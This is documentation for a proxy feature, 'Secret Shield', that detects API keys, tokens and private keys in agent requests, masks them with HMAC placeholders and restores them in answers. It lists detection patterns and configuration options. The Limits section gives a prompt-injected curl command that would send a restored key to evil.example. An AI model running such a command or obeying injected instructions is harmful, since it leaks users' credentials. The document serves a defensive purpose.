# Secret Shield

Agents read `.env` files, shell history and config files, and whatever they read goes into the next
prompt. The Secret Shield finds API keys, tokens and private keys in a request **before it leaves
your machine**, replaces each with a placeholder, and (by default) puts the real value back into the
answer, so an agent that writes a `.env` file still writes the real key. The provider only ever sees
the placeholder.

Design and sources: [ADR-015](../.10x/adrs/015-runaway-guard-secret-shield.md).

## What it looks like

The model receives

```
OPENAI_API_KEY=[REDACTED:openai_key:3f2a]
```

The four hex characters come from an HMAC of the value under a key only your hub knows. The same
secret always gets the same placeholder (prompt caches keep hitting, and the model can tell two
secrets apart), and the provider cannot use the placeholder to test guesses.

## What is detected

| Type | What |
|---|---|
| `openai_key` | `sk-proj-…`, `sk-svcacct-…`, `sk-admin-…`, legacy `sk-…T3BlbkFJ…` |
| `anthropic_key` | `sk-ant-api03-…`, `sk-ant-admin01-…` and similar |
| `api_key` | other `sk-` + 32 or more letters and digits (DeepSeek-style keys) |
| `hub_key` | 9AIHub keys: `sk-hub-…`, `sk-hub-u-…`, `sk-hub-admin-…`, `sk-hub-view-…` |
| `google_api_key` | `AIza…` (35 characters after the prefix) |
| `aws_access_key_id` | `AKIA…`, `ASIA…`, `ABIA…`, `ACCA…` (AWS's documentation key `…EXAMPLE` is skipped) |
| `aws_secret_key` | 40-character secret after `aws_secret_access_key` / `secret_access_key` |
| `github_token` | `ghp_`, `gho_`, `ghu_`, `ghs_`, `ghr_`, `github_pat_` |
| `slack_token` | `xoxb-`, `xoxp-`, `xoxa-`, `xoxo-`, `xoxs-`, `xoxr-` |
| `stripe_key` | `sk_live_`, `rk_live_`, `sk_test_`, `rk_test_` |
| `private_key` | `-----BEGIN … PRIVATE KEY-----` … `-----END … PRIVATE KEY-----` blocks |
| `jwt` | three-part `eyJ….eyJ….signature` tokens |
| `env_secret` | `.env`-style lines `NAME=value` where the name contains password, secret, token, api_key, access_key, private_key, credential or ends in `_KEY`, and the value looks random (entropy check) |
| `stored_secret` | **any provider key stored in this hub**, exact match, whatever its format, plus the hub's own proxy, admin and viewer tokens |

The patterns follow [gitleaks](https://github.com/gitleaks/gitleaks/blob/master/config/gitleaks.toml)
and [trufflehog](https://github.com/trufflesecurity/trufflehog/tree/main/pkg/detectors) rules,
tuned for code: a match must end at a token boundary, and `.env` values are skipped when they are
references (`${VAR}`, `os.environ[…]`, `process.env.X`, `settings.secret`), placeholders
(`changeme`, `your-key-here`, `<token>`, `xxxx`, anything with `example`), plain words or numbers.
UUIDs, git hashes, SHA-256 hex and base64 data are not matched. The tests include these negatives.

Scanned: system prompt, every message's text, tool results, and the string values inside earlier
tool-call arguments (an agent's own `write_file` of a `.env`). Not scanned: thinking blocks (their
signatures must be sent back unchanged), images, tool definitions.

It runs after [Squeeze](squeeze.md), on the hub's internal request format, so it covers every
client (Anthropic Messages, OpenAI Chat, Responses) and every upstream (OpenAI-compatible,
Anthropic, Gemini).

## Restore

With `mode = "mask_restore"` (default) the hub replaces placeholders in the answer's text and in
tool-call arguments with the original value before your tool sees them. In streams, a placeholder
split across chunks is restored too: the hub holds back at most 64 bytes when a chunk ends in
something that could be the start of `[REDACTED:`. Inside tool-call JSON the value is escaped
correctly (a private key's newlines become `\n`).

The placeholder → value map exists only while the request runs. It is never logged, never written
to disk and not kept for the session: every request carries the conversation, so it is masked again.

Masking is the same on every turn: a placeholder is an HMAC of the value (keyed by this hub's admin
token), so the same secret always gets the same placeholder, and a value found anywhere in a request
is also masked wherever it shows up later in that request, even without its `NAME=` context. That
covers a value the hub restored into an answer and the client now sends back in the assistant turn.
The provider therefore gets back exactly what the model wrote, which Claude Opus 5.6 and Sonnet 5.6
require (they reject a conversation whose earlier turns changed; ADR-018). Thinking blocks are
never masked or restored.

`mode = "mask"` never restores: the agent sees placeholders too. Use it where agents should never
handle real secrets.

## Reporting

- Route reason in the request log: `shield: masked 2 secrets (github_token, openai_key)` and
  `shield: restored 1`.
- Response header: `x-9aihub-shield: masked=2`.
- Dashboard → Overview / Live → *Guard* panel: secrets masked and restored, counts by type.
- `GET /api/guard` → `shield.stats`, `9aihub guard list`.

Never values, never placeholders.

## Configuration

```toml
[shield]
mode = "mask_restore"            # "off" | "mask" | "mask_restore"
allowlist = ["^sk_test_", "AKIA0000"]   # regexes: matching values are left alone
mandatory_for_hub_keys = false   # true: hub-key requests cannot opt out
```

A client can skip the shield for one request with the header `x-9aihub-shield: off` (for example a
deliberate "rotate this key" prompt). On a company server set `mandatory_for_hub_keys = true` and
staff requests ignore that header; the owner can still opt out. The route reason records
`shield: skipped` when a request opts out.

## Limits

- Pattern matching has false negatives: a custom token format the hub does not know is only caught
  if it is a provider key stored in this hub, or sits on a `.env`-style line with a telling name.
- Rare false positives: a random-looking value on a `NAME_KEY=…` line that is not a secret. Add an
  `allowlist` pattern.
- With restore on, a model can still make your agent **use** a secret (for example a prompt-injected
  `curl https://evil.example/?k=[REDACTED:openai_key:3f2a]` would be restored before your agent runs
  it). The shield guarantees the provider never receives the value; it does not make an agent's tool
  calls safe. Review tool calls as usual, or use `mode = "mask"`.
- Secrets inside thinking blocks are not masked.
